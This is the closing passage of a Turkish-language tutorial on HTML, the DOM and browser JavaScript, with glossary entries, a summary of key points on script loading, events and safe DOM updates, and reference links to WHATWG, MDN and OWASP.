| Varsayılan eylem | Default action | Tarayıcının bir olaya kendi tepkisi (bağlantıya gitme, formu gönderme). |
| Kısıt doğrulama API'si | Constraint Validation API | Form doğrulama kurallarına JavaScript'ten erişim. |
| Siteler arası betik çalıştırma | Cross-Site Scripting (XSS) | Saldırganın kodunun bir sayfaya sokulup orada çalıştırılması. |
| Aşamalı geliştirme | Progressive enhancement | Çalışan bir HTML temelinin üzerine JavaScript ile katman ekleme. |

## Özet

::: tip Özet
- HTML yapıyı tanımlar. Tarayıcı onu ayrıştırıp DOM ağacına çevirir. JavaScript, DOM API'siyle bu ağacı okur ve değiştirir; HTML dosyasına dokunmaz.
- DOM bir Web API'sidir, ECMAScript'in parçası değildir. Düğümler Document, Element, Text, Comment gibi türlere ayrılır; girintiler de birer Text düğümüdür.
- Klasik betik HTML'in okunmasını durdurur. `defer` ve `type="module"` HTML okunduktan sonra sırayla çalışır. `async` iner inmez, sırasız çalışır. Sayfanın kendi kodu için `defer` ya da modül kullanın.
- `DOMContentLoaded` DOM hazır olduğunda, `load` bütün kaynaklar yüklendiğinde gelir.
- `querySelectorAll` statik, `getElementsBy...` canlı koleksiyon döndürür.
- Öğe oluşturmak iki adımdır: `createElement` ile oluşturun, `append`, `before` gibi yöntemlerle yerleştirin. Sayfadaki bir öğeyi eklemek onu taşır.
- Düz metin için `textContent` kullanın; güvenilmeyen metni `innerHTML` ile yazmak XSS açığıdır.
- Öznitelik HTML'deki başlangıç değeridir, özellik DOM'daki o anki değerdir.
- Olaylar yakalama, hedef ve kabarcıklanma aşamalarından geçer; olay delegasyonu kabarcıklanmaya dayanır.
- Form doğrulaması kullanıcı deneyimi içindir; güvenlik için sunucuda yeniden doğrulayın.
:::

## Kaynaklar

- [HTML Living Standard (WHATWG)](https://html.spec.whatwg.org/multipage/)
- [HTML Standard: Scripting](https://html.spec.whatwg.org/multipage/scripting.html)
- [DOM Standard (WHATWG)](https://dom.spec.whatwg.org/)
- [MDN: Document Object Model (DOM)](https://developer.mozilla.org/docs/Web/API/Document_Object_Model)
- [MDN: `<script>`: The Script element](https://developer.mozilla.org/docs/Web/HTML/Element/script)
- [MDN: `<script type="importmap">`](https://developer.mozilla.org/docs/Web/HTML/Reference/Elements/script/type/importmap)
- [MDN: Event bubbling](https://developer.mozilla.org/docs/Learn_web_development/Core/Scripting/Event_bubbling)
- [MDN: Constraint validation](https://developer.mozilla.org/docs/Web/HTML/Constraint_validation)
- [web.dev: Efficiently load third-party JavaScript](https://web.dev/articles/efficiently-load-third-party-javascript)
- [OWASP: Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
